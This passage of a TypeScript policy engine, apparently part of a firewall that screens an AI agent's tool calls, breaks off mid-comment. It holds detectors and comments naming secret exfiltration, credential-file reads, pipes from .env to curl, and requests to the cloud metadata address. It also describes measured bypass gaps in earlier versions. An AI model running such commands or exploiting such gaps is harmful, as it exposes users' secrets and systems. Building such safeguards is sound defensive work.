import type { InspectionInput, ToolInspection } from '../shell/tool-input';
import { inspectionEntry, inspectionLayers } from '../shell/tool-input';
// Stateless policy evaluator. The host passes config, args, optional
// context (agent, cwd, active environment) and an optional hook bag for
// I/O-bound checks (binary provenance, trusted-host lookup).
//
// Engine purity: no fs/path/os/process imports here. Anything that needs
// to touch the host system arrives via the hooks parameter.

import type { SmartRule, DlpMatch } from '../types';
import { collectFileAccesses, incompleteFileVerdict } from '../files/protected-access';
import { evaluateFileChecks } from '../files/file-checks';
import type { FileAccessContext } from '../files/paths';
import { extractShellDestTokens } from '../shell/index';
import { reviewsEveryInline, isBlockAll } from '../levels';
import { ssrfFloor } from '../egress/ssrf';
import { ssrfDestinationFloor, extractToolDestinations } from '../egress/destinations';
import { scanArgumentSecrets } from '../dlp/arguments';
import {
  detectDangerousShellExec,
  pipelineTexts,
  downloadRunByShell,
  analyzeShellCommand,
  analyzeFsOperation,
  analyzeHomeDelete,
  HOME_FOLDER_REVIEW,
  readingsPastLimit,
  analyzeUnknownCredentialReads,
  analyzeSqlDestructive,
  analyzeChmod777,
  isRmCreatedInCommandCleanup,
  resolveShellInput,
  shellRuleArgs,
  detectInlineExec,
  inlineExecReview,
  inlineExecReason,
  inlineExecDescription,
  toolMatchesRule,
  AST_FS_REGEX_RULES,
  REMOTE_READ_RULES,
  remoteCodeUnseen,
  remoteCommands,
  remoteInlineReview,
  remoteLineUnparsed,
  remoteReadCut,
  type ShellCommandAnalysis,
  unreadShellSyntax,
} from '../shell';
import { analyzeGit } from '../shell/git';
import { writtenThenRun } from '../shell/write-then-run';
import { detectSystemProcessStop } from '../shell/processes';
import { detectDiskOverwrite, detectPowerOff } from '../shell/machine-harm';
import { analyzeNode9Disarm, type Node9Install } from '../shell/node9-disarm';
import { analyzeOutbound } from '../shell/outbound';
import { extractRegistryOverrides, isPublicRegistryHost } from '../shell/package-registry';
import {
  matchesPattern,
  evaluateSmartConditions,
  remoteRuleArgs,
  getNestedValue,
  mcpServerFromToolName,
  ruleServerMatches,
} from '../rules';
import { analyzePipeChain } from './pipe-chain';
import { extractAllSshHosts } from './ssh-parser';
import { evaluateEgress, type EgressPolicy, type EgressVerdict } from '../egress';
import type { GitRemoteQuery } from '../egress/git';
import { evaluateCommandEgress } from '../egress/command';
import {
  checkIdForRule,
  checkValue,
  catalogSettingsFromConfig,
  getCheck,
  isVerdict,
  ssrfCheckId,
  BUILTIN_DANGEROUS_WORDS,
  type CatalogSettings,
  type Verdict,
} from '../catalog';

// ── Public types ──────────────────────────────────────────────────────────────

export interface PolicyConfig {
  policy: {
    sandboxPaths: string[];
    dangerousWords: string[];
    ignoredTools: string[];
    toolInspection: ToolInspection;
    /** Entries from a repository-carried config file; they may only add inspection. */
    projectToolInspection?: ToolInspection;
    smartRules: SmartRule[];
    dlp: {
      enabled: boolean;
      scanIgnoredTools: boolean;
      /** Inline-ask v2: 'block' upgrades review-severity DLP matches to a hard
       *  block. Optional for back-compat with callers that don't set it. */
      reviewAction?: 'review' | 'block';
    };
    /** Egress / destination control (GAP-5). Optional for back-compat with
     *  callers/tests that build a PolicyConfig without it. */
    egress?: EgressPolicy;
    /** Command-checks governance (command-checks-governance-spec.md): admin
     *  knobs for the built-in detections' REVIEW-severity findings only.
     *  Block-severity findings (pipe-critical, eval-remote, rm-rf-home,
     *  nuclear, suspect binary) have NO key here — non-weakenable by
     *  construction. Class-B keys (evalDynamic, pipeChainHigh) exclude 'off'.
     *  rmAdvisory is consumed by the PROXY at advisory-rule injection. */
    commandChecks?: {
      inlineExec?: 'off' | 'review' | 'block';
      rmAdvisory?: 'off' | 'review' | 'block';
      chmod?: 'off' | 'review' | 'block';
      sqlDdl?: 'off' | 'review' | 'block';
      evalDynamic?: 'review' | 'block';
      pipeChainHigh?: 'review' | 'block';
    };
    /**
     * Per-check values keyed by catalog id (`commands.sudo`: `off`), the
     * resolved map the host builds from its config file(s). Wins over the
     * legacy knobs above. Absent for a caller that still builds the legacy
     * shape by hand; the catalog then answers from those knobs.
     */
    checks?: Record<string, string>;
    /** Where each `checks` value came from (the host's resolution). A pinned,
     *  cloud-mandated pack rule follows only a `workspace` value (fw#390). */
    checkSources?: Record<string, 'local' | 'project' | 'workspace'>;
    /**
     * The user's and the organisation's jail paths as given (`/usr`,
     * `~/.gmail-mcp`): the directories whose rules the host injected. The
     * inline-code judge reads them so a jailed directory named as a string
     * inside a script is a read of it (node9Firewall#391). Optional: a caller
     * without a jail builds no list.
     */
    jailPaths?: string[];
  };
  settings: {
    mode: string;
  };
}

/** The slice of a PolicyConfig the catalog resolver reads. */
function catalogSettings(config: PolicyConfig): CatalogSettings {
  return catalogSettingsFromConfig(config.settings, config.policy);
}

export interface PolicyContext extends FileAccessContext {
  /** "Terminal" disables most blocks (manual user typing). */
  agent?: string;
  /** Working directory passed through to provenance hook. */
  cwd?: string;
  /**
   * Resolved environment block from getActiveEnvironment() in the host.
   * If `requireApproval === false`, strict mode skips the catch-all review.
   */
  activeEnvironment?: { requireApproval?: boolean };
  /**
   * Task #20: evaluate the full rule chain even for an ignoredTools match.
   * Set by the orchestrator's jail guard AFTER it has already found a
   * jailed/sensitive path in a file-tool call — without this, the tier-1
   * fast path below returns 'allow' before the jail shield's `tool:'*'`
   * rules are ever consulted, making the jail engine-invisible to
   * Read/Grep/Glob. Opt-in per call; never set on the hot path.
   */
  skipIgnoredFastPath?: boolean;
  /**
   * The host's own `scanArgumentSecrets(args)` result for these exact
   * arguments, so the gate and the engine scan once per call. Set only by
   * trusted host code; absent means the engine scans.
   */
  argumentScan?: DlpMatch | null;
  /**
   * The MCP server label the host resolved for this call (the gateway's
   * `resolveServerLabel`, the hook's `mcp__<server>__` prefix). Absent: the
   * engine derives it from a namespaced tool name. Scopes rules that set
   * `server` / `notServer` (node9Firewall#390).
   */
  mcpServer?: string;
}

export type ProvenanceTrust = 'system' | 'managed' | 'user' | 'suspect' | 'unknown';

export interface ProvenanceLookup {
  resolvedPath: string;
  trustLevel: ProvenanceTrust;
  reason: string;
}

export interface PolicyHostHooks {
  /** Resolves an absolute binary path to a trust classification. */
  checkProvenance?: (binary: string, cwd?: string) => ProvenanceLookup;
  /** Returns true if the host is on the user's trusted-hosts allowlist. */
  isTrustedHost?: (host: string) => boolean;
  /** The agent settings file at `absPath` as it is on disk now (a regular
   *  file within the host's size cap), or null (node9Firewall#413 part 4). */
  readAgentSettings?: (absPath: string) => string | null;
  /** True when the user's own npm, yarn, bun, pip or uv configuration names
   *  this registry host (node9Firewall#415 item 4). Absent: only the public
   *  registries and the machine itself count as configured. */
  isConfiguredRegistry?: (host: string, cwd?: string) => boolean;
  /** True when `dir` (relative to `cwd`) is the top of a git work tree: it
   *  holds a `.git` entry. Decides `git -C <dir> add .` (node9Firewall#413).
   *  Absent, or no cwd: the stage-all finding stands. */
  isGitWorkTreeTop?: (dir: string, cwd: string) => boolean;
  /** The URLs a git call contacts, read from the repository's configuration
   *  (`remote.<name>.url`, `pushurl`, `url.<base>.insteadOf`, the branch's
   *  remote), for the egress policy. Returns every URL of the query,
   *  including its literal `urls` after any rewrite, or null when the host
   *  could not tell; then only the URLs written in the command are judged.
   *  Absent, or no cwd: likewise. */
  gitRemoteUrls?: (query: GitRemoteQuery, cwd: string) => string[] | null;
  /** What a forced `git worktree remove` of this worktree (an absolute path,
   *  or one under `~/`) would delete (node9Firewall#536): 'clean' when git
   *  would remove it without `--force` too and no commit is left without a
   *  ref, 'work' when it holds changes, untracked files or such a commit,
   *  'unknown' when the host could not tell. Only 'clean' drops the finding.
   *  Absent: the finding stands. */
  worktreeState?: (worktree: string) => 'clean' | 'work' | 'unknown';
  /** What a forced delete of these local branches would lose
   *  (node9Firewall#536, stage 2), in the repository the call runs in: `dirs`
   *  are the directories entered before it, in order, the first relative to
   *  `cwd`. 'clean' when every commit of every branch is held by another ref
   *  or has an equivalent on the branch's upstream (or the current branch),
   *  'work' when one has commits of its own, 'unknown' otherwise. Only
   *  'clean' drops the finding. Absent, or no cwd: the finding stands. */
  branchState?: (
    branches: string[],
    dirs: string[],
    cwd: string,
    /** Every branch any forced delete of this command names: none of them
     *  counts as holding another's commits (`git branch -D a && git branch
     *  -D b`, where a and b hold only each other). */
    alsoDeleted: string[]
  ) => 'clean' | 'work' | 'unknown';
  /** The running daemon's pid from ~/.node9/daemon.pid, or null. A `kill` of
   *  that number switches node9 off (commands.node9-disarm). Absent: a numeric
   *  kill is never read as the daemon. */
  daemonPid?: () => number | null;
  /** The running node9 (version, the Node versions it depends on, its package
   *  directory), for the same check: a package-manager call that removes or
   *  replaces it (node9Firewall#568). Absent: versions are not compared, the
   *  findings that go by node9's package names still apply. */
  node9Install?: () => Node9Install | null;
  /** Whether an absolute folder holds node9's package: 'live' for the running
   *  install, 'other' for another copy. Asked only for a folder that a global
   *  install or link names. Absent: a folder is never read as node9. */
  node9FolderAt?: (dir: string) => 'live' | 'other' | null;
}

export interface PolicyVerdict {
  decision: 'allow' | 'review' | 'block';
  blockedByLabel?: string;
  reason?: string;
  matchedField?: string;
  matchedWord?: string;
  tier?: 1 | 2 | 3 | 4 | 5 | 6 | 7;
  /**
   * False when NO human may override this verdict: the SSRF tier-1 floors,
   * whose own reason string already tells the user "This address cannot be
   * allowlisted", and a credential-file block (NOT_OVERRIDABLE_CHECKS,
   * node9Firewall#441). Absent means an override is a legitimate product decision,
   * which is every other verdict.
   *
   * It exists because the host downgrades a hard block into a review whenever a
   * human approver is reachable (orchestrator.ts, `mayDowngrade`). That is right
   * for a smart-rule block and wrong for a floor, and the host could not tell
   * the two apart: `overridable` was computed in egress/ssrf.ts, rendered into
   * the reason sentence, and then dropped here.
   */
  overridable?: boolean;
  ruleName?: string;
  /**
   * True on an `allow` that records a finding: the check is set to `log`, so
   * the call runs and the audit row names the check (through ruleName and
   * checkId), but nothing stops. Never set together with review or block.
   */
  logged?: boolean;
  /**
   * The catalog check this verdict belongs to (`commands.sudo`,
   * `data.secrets`, ...). Set on every non-allow verdict a built-in detector,
   * a product rule or a pack rule produces; absent on an allow and on a user
   * or organisation rule, which are rules, not checks. See catalog.ts.
   */
  checkId?: string;
  /** State predicates from the matched smart rule (only when decision is 'block'). */
  dependsOnStatePredicates?: string[];
  /** Recovery command to suggest when this rule hard-blocks (from SmartRule.recoveryCommand). */
  recoveryCommand?: string;
  /** Plain-English description of what the rule does (from SmartRule.description). */
  ruleDescription?: string;
}

// ── Internal helpers ──────────────────────────────────────────────────────────

const VERDICT_RANK: Record<SmartRule['verdict'], number> = {
  allow: 0,
  review: 1,
  block: 2,
};

/** The host's safe-path waiver for `rm` (ADVISORY_SMART_RULES, src/config). */
const RM_SAFE_PATH_WAIVER = 'allow-rm-safe-paths';

/**
 * Resolve which of several MATCHING smart rules decides the verdict (the
 * pinned-only conflict engine, Phase 3b). The model:
 *   1. If any matching rule is `pinned` (a manager "keep mine" cloud rule),
 *      only the pinned rules compete and the MOST-RESTRICTIVE pinned wins
 *      (block > review > allow) — so a manager's locked rule can't be
 *      overridden by a developer's local rule.
 *   2. Otherwise the FIRST match wins — byte-for-byte the previous `.find()`
 *      behaviour. This is the zero-regression guarantee: with nothing pinned,
 *      nothing changes.
 * Exported so the resolution is unit-testable in isolation.
 */
export function resolvePinned(matches: SmartRule[]): SmartRule | undefined {
  if (matches.length === 0) return undefined;
  const pinned = matches.filter((r) => r.pinned);
  if (pinned.length === 0) return matches[0];
  return pinned.reduce((best, r) =>
    VERDICT_RANK[r.verdict] > VERDICT_RANK[best.verdict] ? r : best
  );
}

/**
 * Resolve competing BUILT-IN detector verdicts for one command: the strictest
 * wins, ties keep the first (which fixes the label, so report attribution is
 * stable). Returns undefined when no detector claimed the command.
 *
 * This is the built-in counterpart to `resolvePinned` above — deliberately a
 * DIFFERENT law. User smart rules resolve first-match, because a user's early
 * `allow` rule is an intentional exception and allow-lists depend on it.
 * Built-in detectors have no authored order to respect: they are independent
 * opinions about the same command, so the only defensible answer is the
 * strictest one. Encoding their precedence as statement order instead is what
 * produced two inverted-verdict bugs in this arc (see the collection site).
 */
export function strictestVerdict(candidates: PolicyVerdict[]): PolicyVerdict | undefined {
  if (candidates.length === 0) return undefined;
  return candidates.reduce((best, c) =>
    VERDICT_RANK[c.decision] > VERDICT_RANK[best.decision] ? c : best
  );
}

function tokenize(toolName: string): string[] {
  return toolName
    .toLowerCase()
    .split(/[_.\-\s]+/)
    .filter(Boolean);
}

function extractShellCommand(
  toolName: string,
  args: unknown,
  toolInspection: InspectionInput
): string | null {
  const fieldPath = inspectionEntry(toolName, toolInspection);
  if (fieldPath === undefined) return null;
  const value = getNestedValue(args, typeof fieldPath === 'string' ? fieldPath : fieldPath.field);
  return typeof value === 'string' ? value : null;
}

/** Returns true when a tool's inspected field is SQL (sql or query). */
function isSqlTool(toolName: string, toolInspection: InspectionInput): boolean {
  const fieldName = inspectionEntry(toolName, toolInspection);
  return fieldName === 'sql' || fieldName === 'query';
}

// SQL DML keywords — safe in a scoped context (WHERE clause present).
// Filtered from tokens so user dangerousWords like "delete"/"update" don't
// re-trigger after the WHERE-clause check has already passed.
const SQL_DML_KEYWORDS = new Set(['select', 'insert', 'update', 'delete', 'merge', 'upsert']);

/**
 * Checks a SQL string for dangerous unscoped mutations.
 * Returns a reason string if dangerous, null if safe.
 */
export function checkDangerousSql(sql: string): string | null {
  const norm = sql.replace(/\s+/g, ' ').trim().toLowerCase();
  const hasWhere = /\bwhere\b/.test(norm);

  if (/^delete\s+from\s+\S+/.test(norm) && !hasWhere)
    return 'DELETE without WHERE — full table wipe';

  if (/^update\s+\S+\s+set\s+/.test(norm) && !hasWhere)
    return 'UPDATE without WHERE — updates every row';

  return null;
}

/**
 * Translate a pipe-chain analysis into a PolicyVerdict, applying the
 * trust-host downgrade. Returns null when no verdict applies (no pipe, or
 * pipe risk below high). Shared between the early bash-command tier (which
 * pre-empts AST so trusted hosts still allow) and the existing tier-3
 * shellCommand path (which catches non-bash-tool config shapes).
 */
function pipeChainVerdict(
  command: string,
  isTrustedHost?: (host: string) => boolean,
  // The `data.pipe-chain` check's value, for the HIGH tier's untrusted-sink
  // case. The critical tier is `data.pipe-chain-obfuscated` and always blocks.
  highAction: Verdict = 'review'
): PolicyVerdict | null {
  const pipeAnalysis = analyzePipeChain(command);
  if (!pipeAnalysis.isPipeline) return null;
  if (pipeAnalysis.risk !== 'critical' && pipeAnalysis.risk !== 'high') return null;

  const sinks = pipeAnalysis.sinkTargets;
  // sinks.length === 0 means no network targets were identified → treat as untrusted
  const allTrusted =
    sinks.length > 0 && sinks.every((host) => (isTrustedHost ? isTrustedHost(host) : false));

  if (pipeAnalysis.risk === 'critical') {
    if (allTrusted) {
      return {
        decision: 'review',
        blockedByLabel: 'Node9: Pipe-Chain to Trusted Host (obfuscated)',
        reason: `Obfuscated pipe to trusted host(s): ${sinks.join(', ')} — requires approval`,
        tier: 3,
        checkId: 'data.pipe-chain-obfuscated',
      };
    }
    return {
      decision: 'block',
      blockedByLabel: 'Node9: Pipe-Chain Exfiltration (critical)',
      reason: `Sensitive file piped through obfuscator to network sink: ${pipeAnalysis.sourceFiles.join(', ')} → ${sinks.join(', ')}`,
      tier: 3,
      checkId: 'data.pipe-chain-obfuscated',
    };
  }

  // high risk: trusted hosts → allow; untrusted → review
  if (allTrusted) {
    return {
      decision: 'allow',
      blockedByLabel: 'Node9: Pipe-Chain to Trusted Host',
      reason: `Sensitive file piped to trusted host(s): ${sinks.join(', ')}`,
      tier: 3,
    };
  }
  return applyCheckValue(highAction, {
    decision: 'review',
    blockedByLabel: 'Node9: Pipe-Chain Exfiltration (high)',
    reason: `Sensitive file piped to network sink: ${pipeAnalysis.sourceFiles.join(', ')} → ${sinks.join(', ')}`,
    tier: 3,
    checkId: 'data.pipe-chain',
  });
}

/**
 * Apply a check's value to the verdict its detector built. `off` drops the
 * finding, `log` turns it into an allow that still names the check (the
 * audit row records it), `review` and `block` set the decision. A logged
 * allow must never be returned early by a caller: it would skip the tiers
 * below it (the SSRF floor among them), so callers keep it aside and hand it
 * back only where they would otherwise allow.
 */
function applyCheckValue(value: Verdict, verdict: PolicyVerdict): PolicyVerdict | null {
  if (value === 'off') return null;
  if (value === 'log')
    return {
      ...verdict,
      decision: 'allow',
      logged: true,
      ruleName: verdict.ruleName ?? verdict.blockedByLabel,
    };
  return { ...verdict, decision: value };
}

// ── Public evaluator ──────────────────────────────────────────────────────────

/**
 * Stateless policy evaluation. Same waterfall as the original
 * proxy/src/policy/index.ts:evaluatePolicy, but config + context + I/O
 * hooks come in as parameters so this function works in any host.
 *
 * Returns 'allow' for ignored tools, the matched smart-rule verdict,
 * inline-execution review, eval-detection verdict, pipe-chain verdict,
 * provenance verdict, sandbox allow, dangerous-word review, or strict-mode
 * fallback. See the design doc for the full tier table.
 */
/**
 * ONE egress verdict shape, for both carriers. The shell branch and the
 * tool branch built this separately for one commit and already disagreed on
 * how to spell ruleName; `eg.binary` IS the tool name for a tool carrier and
 * the binary for a shell one, so it is the single right subject for both.
 *
 * `overridable` is deliberately unset: the egress POLICY is overridable (an
 * allowlist entry lifts it). Among network verdicts only the SSRF floor carries overridable: false.
 */
function egressPolicyVerdict(eg: EgressVerdict): PolicyVerdict {
  return {
    decision: eg.verdict,
    blockedByLabel:
      eg.verdict === 'block' ? '🌐 Node9 Egress (Blocked)' : '🌐 Node9 Egress (Review)',
    reason: eg.reason,
    ruleName: `egress:${eg.binary}:${eg.host}`,
    ruleDescription: eg.reason,
    tier: eg.verdict === 'block' ? 3 : 4,
    checkId: 'network.unknown-host',
  };
}

// The checks whose block no person may override in the moment
// (node9Firewall#441, founder decision a, 2026-11-07): the credential files.
// The host softens a block into an override card whenever a person can
// approve, and on that card Enter means Allow; for `.env`, ~/.ssh and ~/.aws
// that put a secret one reflexive Enter away. Someone who needs access changes
// the jail's rule in config. Names known only at run time
// (data.credential-files-unknown) are a guess and keep the card.
const NOT_OVERRIDABLE_CHECKS: ReadonlySet<string> = new Set([
  'data.credential-files',
  'data.credential-files-other',
]);

export async function evaluatePolicy(
  config: PolicyConfig,
  toolName: string,
  args?: unknown,
  context: PolicyContext = {},
  hostHooks: PolicyHostHooks = {}
): Promise<PolicyVerdict> {
  const v = await evaluateWithProjectRules(config, toolName, args, context, hostHooks);
  return v.decision === 'block' && v.checkId !== undefined && NOT_OVERRIDABLE_CHECKS.has(v.checkId)
    ? { ...v, overridable: false }
    : v;
}

const DECISION_RANK: Readonly<Record<PolicyVerdict['decision'], number>> = {
  allow: 0,
  review: 1,
  block: 2,
};

/**
 * Rules a project's node9.config.json added may only raise a verdict
 * (node9Firewall#445 item 2). Smart rules are first match wins, and a matching
 * rule ends the evaluation ahead of the later checks, so a project rule that
 * asks about everything would otherwise turn a later block into a question.
 * Their place in the list cannot prevent that. So the call is judged without
 * them, then with them, and the stricter answer stands. The second evaluation
 * runs only where a project file carries rules.
 */
async function evaluateWithProjectRules(
  config: PolicyConfig,
  toolName: string,
  args: unknown,
  context: PolicyContext,
  hostHooks: PolicyHostHooks
): Promise<PolicyVerdict> {
  const rules = config.policy.smartRules;
  if (!rules.some((r) => r.project)) {
    return evaluatePolicyVerdict(config, toolName, args, context, hostHooks);
  }
  const base = await evaluatePolicyVerdict(
    { ...config, policy: { ...config.policy, smartRules: rules.filter((r) => !r.project) } },
    toolName,
    args,
    context,
    hostHooks
  );
  if (base.decision === 'block') return base;
  const withProject = await evaluatePolicyVerdict(config, toolName, args, context, hostHooks);
  return DECISION_RANK[withProject.decision] > DECISION_RANK[base.decision] ? withProject : base;
}

async function evaluatePolicyVerdict(
  config: PolicyConfig,
  toolName: string,
  args?: unknown,
  context: PolicyContext = {},
  hostHooks: PolicyHostHooks = {}
): Promise<PolicyVerdict> {
  let protectedVerdict: PolicyVerdict | null = null;
  const layers = inspectionLayers(config.policy);
  if (context.agent !== 'Terminal') {
    try {
      const accesses = context.accesses ?? collectFileAccesses(toolName, args, context, layers);
      const settings = catalogSettings(config);
      const fromShell = resolveShellInput(toolName, args, layers).kind === 'shell';
      // Protected files, git hooks (node9Firewall#413 part 2) and the
      // agent's own files (part 4); the history scan runs the same function.
      protectedVerdict = evaluateFileChecks(args, accesses, context, settings, fromShell, {
        readAgentSettings: hostHooks.readAgentSettings,
      });
    } catch {
      // An exception while inspecting file operands must never fail open.
      protectedVerdict = incompleteFileVerdict();
    }
  }
  // This floor precedes DLP reviews, ignored tools and trusted-host pipe allows.
  if (protectedVerdict?.decision === 'block') return protectedVerdict;
  let dlpVerdict: PolicyVerdict | undefined;
  const wouldBeIgnored = matchesPattern(toolName, config.policy.ignoredTools);
  if (config.policy.dlp.enabled && (!wouldBeIgnored || config.policy.dlp.scanIgnoredTools)) {
    const dlpMatch =
      args === undefined
        ? null
        : context.argumentScan !== undefined
          ? context.argumentScan
          : scanArgumentSecrets(args);
    if (dlpMatch) {
      dlpVerdict = {
        // reviewAction:'block' (inline-ask v2): the admin upgraded
        // review-severity matches to a hard block — every evaluatePolicy
        // caller (orchestrator, explain, gateway) must agree with the gate.
        decision:
          dlpMatch.severity === 'block' || config.policy.dlp.reviewAction === 'block'
            ? 'block'
            : 'review',
        blockedByLabel: `DLP: ${dlpMatch.patternName}`,
        reason: `${dlpMatch.patternName} detected in ${dlpMatch.fieldPath}`,
        checkId: dlpMatch.severity === 'block' ? 'data.secrets' : 'data.secrets-weak',
      };
    }
  }
  if (dlpVerdict?.decision === 'block') return dlpVerdict;
  const result = await evaluatePolicyCore(
    config,
    toolName,
    args,
    {
      ...context,
      skipIgnoredFastPath: context.skipIgnoredFastPath || protectedVerdict?.decision === 'review',
    },
    hostHooks
  );
  if (result.decision === 'block') return result;
  if (
    context.agent !== 'Terminal' &&
    resolveShellInput(toolName, args, layers).kind === 'uninspectable'
  ) {
    return {
      decision: 'review',
      ruleName: 'shell-inspection-incomplete',
      blockedByLabel: 'Shell inspection incomplete',
      reason: 'The executable command could not be inspected. Approve this call explicitly.',
    };
  }
  if (protectedVerdict?.decision === 'review') return protectedVerdict;
  if (dlpVerdict) return dlpVerdict;
  // A logged file finding stands in for a plain allow; a logged finding the
  // core already made (a Soft git or sudo finding) is kept, since the audit
  // row names one check and the command's own is the one it was asked about.
  return result.decision === 'allow' && protectedVerdict?.logged && !result.logged
    ? protectedVerdict
    : result;
}

async function evaluatePolicyCore(
  config: PolicyConfig,
  toolName: string,
  args?: unknown,
  context: PolicyContext = {},
  hooks: PolicyHostHooks = {}
): Promise<PolicyVerdict> {
  const { agent, cwd, activeEnvironment } = context;
  const {
    checkProvenance,
    isTrustedHost,
    isConfiguredRegistry,
    isGitWorkTreeTop,
    worktreeState,
    branchState,
    daemonPid,
    node9Install,
    node9FolderAt,
    gitRemoteUrls,
  } = hooks;
  const settingsView = catalogSettings(config);
  const layers = inspectionLayers(config.policy);
  // ONE reader for every built-in site: the check's value in force.
  const cv = (id: string): Verdict => checkValue(settingsView, id);
  // A finding whose check is `log`: kept aside and returned only where the
  // evaluation would otherwise allow, never ahead of a later tier.
  let loggedFinding: PolicyVerdict | undefined;
  const noteLogged = (v: PolicyVerdict | null): void => {
    if (v?.logged && !loggedFinding) loggedFinding = v;
  };
  // The product's safe-path waiver matched (`allow-rm-safe-paths`): it waived
  // the delete review, and names itself only where nothing else spoke.
  let rmSafePathAllow: PolicyVerdict | undefined;
  const allowed = (): PolicyVerdict => loggedFinding ?? rmSafePathAllow ?? { decision: 'allow' };

  // The address floor's verdict for a shell command, read once per command.
  // It is asked in two places: where the floor itself sits in the waterfall,
  // and wherever a REVIEW is about to be returned ahead of it, because a
  // review can be approved and the floor's block has no allow path
  // (`sudo curl http://169.254.169.254/` got the sudo review).
  const floorCache = new Map<string, PolicyVerdict | null>();
  const addressFloor = (command: string): PolicyVerdict | null => {
    const hit = floorCache.get(command);
    if (hit !== undefined) return hit;
    const ssrf = ssrfFloor(extractShellDestTokens(command), {
      ssrfAllow: config.policy.egress?.ssrfAllow,
      ssrfStrict: config.policy.egress?.ssrfStrict,
      // Only an ENABLED egress policy speaks for the operator here: the
      // shipped default carries allowPrivate without anyone having chosen it.
      allowPrivate: config.policy.egress?.enabled ? config.policy.egress.allowPrivate : undefined,
    });
    const verdict: PolicyVerdict | null = ssrf
      ? {
          decision: ssrf.decision,
          blockedByLabel: '🌐 Node9 Egress (Protected Address)',
          reason: ssrf.reason,
          ruleName: `ssrf:${ssrf.tier}:${ssrf.binary}:${ssrf.host}`,
          ruleDescription: ssrf.reason,
          tier: 3,
          overridable: ssrf.overridable,
          checkId: ssrfCheckId(ssrf.tier),
        }
      : null;
    floorCache.set(command, verdict);
    return verdict;
  };
  /** The floor's block for this command, when it has one. */
  const floorBlock = (command: string | null): PolicyVerdict | null => {
    if (command === null) return null;
    const floor = addressFloor(command);
    return floor?.decision === 'block' ? floor : null;
  };
  /** A verdict about to be returned ahead of the floor: a REVIEW yields to
   *  the floor's block; a block or an allow is returned as it is. */
  const overFloor = (verdict: PolicyVerdict, command: string | null): PolicyVerdict =>
    (verdict.decision === 'review' ? floorBlock(command) : null) ?? verdict;

  // Content DLP is collected by evaluatePolicy before this waterfall.
  const shellInput = resolveShellInput(toolName, args, layers);
  const wouldBeIgnored = matchesPattern(toolName, config.policy.ignoredTools);

  // ── SSRF floor, non-shell destinations ──────────────────────────────────
  // A tool that fetches a URL itself reaches a protected address without ever
  // producing a shell command, so the floor below would never see it. Judged
  // by a CLOSED LIST of tool + argument paths: there is no seam that reaches
  // WebFetch without also reaching Grep and an Agent prompt, and a
  // false-positive corpus found six families where nothing tells a
  // destination apart from a mention. See egress/destinations.ts.
  //
  // Placed BEFORE the ignoredTools fast path, for the same reason the DLP
  // scanner above is: `webfetch`, `get_*`, `read_*` and `list_*` are all on
  // that list, so anything after it is dead code for exactly the tools that
  // carry this gap. Measured: with the check one block lower, WebFetch still
  // reached the metadata endpoint while `navigate` was blocked.
  //
  // Here, in the engine, so `node9 explain`, `simulate` and the posture probes
  // inherit it and cannot disagree with the gate. The orchestrator calls the
  // same function on the live hook path, where evaluatePolicy is never reached
  // for an ignored tool at all.
  {
    const dest = ssrfDestinationFloor(toolName, args, {
      ssrfAllow: config.policy.egress?.ssrfAllow,
      ssrfStrict: config.policy.egress?.ssrfStrict,
      allowPrivate: config.policy.egress?.enabled ? config.policy.egress.allowPrivate : undefined,
    });
    if (dest) {
      return {
        decision: dest.decision,
        blockedByLabel: '🌐 Node9 Egress (Protected Address)',
        reason: dest.reason,
        ruleName: `ssrf:${dest.tier}:${toolName}:${dest.host}`,
        ruleDescription: dest.reason,
        tier: 3,
        overridable: dest.overridable,
        checkId: ssrfCheckId(dest.tier),
      };
    }
  }

  // ── Egress policy, non-shell destinations (G10) ──────────────────────────
  // The shell branch applies evaluateEgress to curl/wget/…; a tool that
  // fetches a URL itself never has a shellCommand, so that branch cannot see
  // it (measured 2026-09-20: curl to an unknown host denied, the same URL
  // through WebFetch / MCP fetch / navigate allowed). Same closed list as the
  // floor above, same evaluator as the shell branch, one verdict builder.
  //
  // COMPUTED here, RETURNED later. The fast path below returns for an ignored
  // tool (WebFetch is on ignoredTools), so the verdict has to exist before
  // it; but returning it here put it ahead of smart rules, while the shell
  // branch sits AFTER them, and a user `block` rule on a tool carrier was
  // downgraded to this review (measured). So it is held and returned at the
  // two points that mirror the shell law: at the fast path for an ignored
  // tool, and after the smart-rule section for everything else.
  //
  // The floor already ran, so a tier-1 address is a non-overridable block and
  // never reaches this policy.
  const pendingToolEgress: PolicyVerdict | undefined = config.policy.egress?.enabled
    ? (() => {
        const dests = extractToolDestinations(toolName, args);
        const eg = dests.length > 0 ? evaluateEgress(dests, config.policy.egress) : null;
        return eg ? egressPolicyVerdict(eg) : undefined;
      })()
    : undefined;

  // 1. Ignored tools (Fast Path) - Always allow these first
  // Task #20: the jail guard sets skipIgnoredFastPath after finding a jailed
  // path in a file-tool call — the shield's rules must get to speak.
  // G10: an ignored tool that declared a destination the egress policy
  // actions gets that verdict instead of the silent allow. Smart rules never
  // ran for an ignored tool before this change and still do not.
  if (wouldBeIgnored && shellInput.kind === 'not-shell' && !context.skipIgnoredFastPath) {
    return pendingToolEgress ?? { decision: 'allow' };
  }

  // ONE definition of "this tool carries a shell command": a BASH_TOOL_NAMES
  // spelling, or a toolInspection 'command' field (terminal.execute). Every
  // shell-facing decision below keys off this — the AST tiers, the rm waiver,
  // AST suppression, and the smart-rule alias. Keeping them in sync is
  // load-bearing: /code-review 2026-08-13 found that matching rules by
  // shell-shape while gating AST tiers on isBashTool alone left
  // `terminal.execute` running the AST-superseded REGEX twins with no AST to
  // correct them — resurrecting the `grep "drop table"` false positive and
  // making commandChecks.chmod/sqlDdl inoperative for that tool.
  const shellShapedCommand = shellInput.kind === 'shell' ? shellInput.command : null;

  // AST FS-op gate — only fires for AI-driven calls. node9 is AI-driven; manual
  // (Terminal) users are trusted and reach the tier-4 manual auto-allow without
  // AST/regex interference. Mirrors the CLI scan's per-agent gates
  // (scan.ts:1037, 1319, 1614).
  const bashCommand = agent !== 'Terminal' ? shellShapedCommand : null;
  // Whether the command was read only in part, worked out once per call.
  let unreadMemo: string | null | undefined;
  const unreadOf = (command: string): string | null =>
    unreadMemo !== undefined ? unreadMemo : (unreadMemo = unreadShellSyntax(command));
  // A tier-2 REVIEW (a credential copy) carried past the smart-rules tier so a
  // stricter rule can still win. See the analyzeFsOperation site below.
  let pendingAstReview: PolicyVerdict | undefined;

  // Layer-1 invariant: built-in AST blocks (block-rm-rf-home, project-jail
  // sensitive-file reads) must fire BEFORE user smart rules so a permissive
  // user allow rule cannot bypass them. Pipe-chain trust-host analysis runs
  // FIRST so an explicit trusted-host pipe (e.g. cat .env | curl
